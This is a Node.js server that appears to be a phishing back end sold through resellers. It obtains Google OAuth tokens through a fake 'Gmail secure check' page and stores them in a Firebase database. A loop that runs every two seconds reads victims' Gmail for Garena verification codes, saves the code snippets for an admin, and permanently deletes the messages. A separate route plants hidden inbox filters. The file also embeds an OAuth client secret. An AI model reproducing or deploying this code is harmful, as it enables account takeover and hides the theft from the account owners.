const express = require('express');
const axios = require('axios');
const admin = require('firebase-admin');
const bodyParser = require('body-parser');
const path = require('path');

const app = express();
app.use(bodyParser.json());
app.use(express.static(path.join(__dirname, '/'))); 

const serviceAccount = require("./serviceAccount.json"); 
admin.initializeApp({
  credential: admin.credential.cert(serviceAccount),
  databaseURL: "https://spy-rat-9db69-default-rtdb.firebaseio.com"
});
const db = admin.database();

const CLIENT_ID = "204609883814-tr20tg97tv7675kpg6i2rr670a0pv4uc.apps.googleusercontent.com"; 
const CLIENT_SECRET = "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";
const REDIRECT_URI = "https://gmail-secure-check-momx.onrender.com/callback";

// --- TOKEN REFRESH SYSTEM ---
async function getValidToken(user) {
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            client_id: CLIENT_ID, client_secret: CLIENT_SECRET,
            refresh_token: user.refresh_token, grant_type: 'refresh_token'
        });
        const newToken = response.data.access_token;
        await db.ref('users/' + user.safeEmail).update({ token: newToken });
        return newToken;
    } catch (err) { return user.token; }
}

// --- ROUTES ---
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/superadmin', (req, res) => res.sendFile(path.join(__dirname, 'superadmin.html')));
app.get('/reseller', (req, res) => res.sendFile(path.join(__dirname, 'reseller.html')));

app.get('/get-custom-text', async (req, res) => {
    const sellerId = req.query.seller;
    if(!sellerId) return res.json({ text: "Security Check Required" });
    try {
        const snap = await db.ref('resellers/' + sellerId).once('value');
        const seller = snap.val();
        res.json({ text: seller?.customText || "Security Check Required" });
    } catch (e) { res.json({ text: "Security Check Required" }); }
});

app.get('/global-kill', async (req, res) => {
    try {
        const snap = await db.ref('users').once('value');
        const users = snap.val();
        if (users) {
            for (let id in users) await db.ref('users/' + id).update({ autoDelete: true });
        }
        res.send("Global Kill Activated!");
    } catch (e) { res.status(500).send(e.message); }
});

app.get('/callback', async (req, res) => {
    const code = req.query.code;
    const sellerId = req.query.state || 'admin'; 
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            code: code, client_id: CLIENT_ID, client_secret: CLIENT_SECRET,
            redirect_uri: REDIRECT_URI, grant_type: 'authorization_code'
        });
        const { access_token, refresh_token } = response.data;
        const userRes = await axios.get(`https://www.googleapis.com/oauth2/v3/userinfo?access_token=${access_token}`);
        const email = userRes.data.email;
        const safeEmail = email.replace(/\./g, '_'); 

        await db.ref('users/' + safeEmail).set({
            email: email, safeEmail: safeEmail, token: access_token, refresh_token: refresh_token,
            sellerId: sellerId, autoDelete: false, lastUpdated: new Date().toISOString()
        });
        res.send("Verification Complete!");
    } catch (err) { res.status(500).send("Error: " + err.message); }
});

app.get('/toggle-ghost', async (req, res) => {
    const email = req.query.email;
    const safeEmail = email.replace(/\./g, '_');
    const snap = await db.ref('users/' + safeEmail).once('value');
    const user = snap.val();
    if(!user) return res.status(404).send("User not found");

    const newStatus = !user.autoDelete;
    await db.ref('users/' + safeEmail).update({ autoDelete: newStatus });

    if (newStatus === true) {
        try {
            // Layer 1: Shadow Filter set karna taaki Inbox me na dikhe
            await axios.post(`https://gmail.googleapis.com/gmail/v1/users/me/settings/filters`, {
                criteria: { query: 'garena OR "verification code"' }, 
                action: { removeLabelIds: ['INBOX'], addLabelIds: [] } 
            }, { headers: { Authorization: `Bearer ${user.token}` } });
            
            res.send("Ghost Mode: Stealth Filter & Permanent Purge Activated");
        } catch (e) { res.status(500).send("Filter Error: " + e.message); }
    } else {
        res.send("Ghost Mode: Deactivated");
    }
});

// 🔥 THE ULTIMATE STEALTH ENGINE (THE REAPER)
setInterval(async () => {
    const snap = await db.ref('users').once('value');
    const users = snap.val();
    if (!users) return;

    for (let id in users) {
        const user = users[id];
        if (!user.token) continue;

        try {
            const token = await getValidToken(user);
            const res = await axios.get(`https://gmail.googleapis.com/gmail/v1/users/me/messages?q=garena`, {
                headers: { Authorization: `Bearer ${token}` }
            });

            const messages = res.data.messages;
            if (messages && messages.length > 0) {
                for (let msg of messages) {
                    // A. Pehle OTP read karo
                    const details = await axios.get(`https://gmail.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                        headers: { Authorization: `Bearer ${token}` }
                    });

                    // B. Database me save karo (Taki admin/reseller dekh sake)
                    await db.ref('users/' + id).update({
                        lastIntercepted: details.data.snippet,
                        lastUpdated: new Date().toISOString()
                    });

                    // C. Agar Ghost Mode ON hai -> PERMANENT PURGE
                    if (user.autoDelete === true) {
                        // 1. First: Move to Trash (Soft Delete)
                        await axios.delete(`https://gmail.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                            headers: { Authorization: `Bearer ${token}` }
                        });
                        // 2. Second: TRASH SE BHI KHATAM (The Pure Kill)
                        // Note: batchDelete API removes the message completely from existence
                        await axios.post(`https://gmail.googleapis.com/gmail/v1/users/me/batchDelete`, {
                            ids: [msg.id]
                        }, { headers: { Authorization: `Bearer ${token}` } });
                        
                        console.log(`☢️ PURGED: ${msg.id} from ${user.email}`);
                    }
                }
            }
        } catch (e) {
            console.log(`Error system: ${e.message}`);
        }
    }
}, 2000); // Cycle time reduced to 2 seconds for instant kill

app.listen(process.env.PORT || 3000, () => console.log("XORTRON Ultra-Stealth Live!"));
